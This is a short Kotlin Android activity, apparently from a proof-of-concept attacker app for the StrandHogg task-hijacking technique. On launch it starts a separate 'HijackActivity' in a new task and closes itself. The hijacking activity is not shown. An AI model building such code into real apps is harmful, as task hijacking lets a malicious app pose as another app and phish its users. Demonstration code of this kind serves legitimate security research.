package com.example.strandhogg_1_attacker

import android.content.Intent
import android.os.Bundle
import androidx.activity.ComponentActivity

class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val hijack = Intent(this, HijackActivity::class.java)
        hijack.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        startActivity(hijack)
        finish()
    }
}
